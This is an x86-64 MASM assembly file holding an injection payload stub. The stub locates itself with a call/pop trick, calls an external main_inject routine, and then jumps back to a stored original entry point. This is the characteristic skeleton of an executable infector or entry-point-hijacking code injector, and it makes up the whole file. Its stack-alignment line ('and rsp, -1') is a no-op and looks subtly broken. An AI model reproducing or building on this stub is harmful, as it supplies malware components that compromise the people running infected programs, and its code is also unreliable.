public __begin_of_code
public payload
public delta

extern main_inject: proto

inject SEGMENT READ EXECUTE
    __begin_of_code:
    payload proc
    
    call _next
    _next:
        pop rbp
        sub rbp, _next - payload

        sub rsp, 16
        and rsp, -1

        push rbp
        call main_inject
        pop rax

        ;call to old AOE
        mov rbx, [rbp + (delta - payload)]
        add rbx, rbp
        jmp rbx
        
    vars:
        ; delta to old AOE
        delta label QWORD
            dq 0

    payload endp

inject ENDS

END
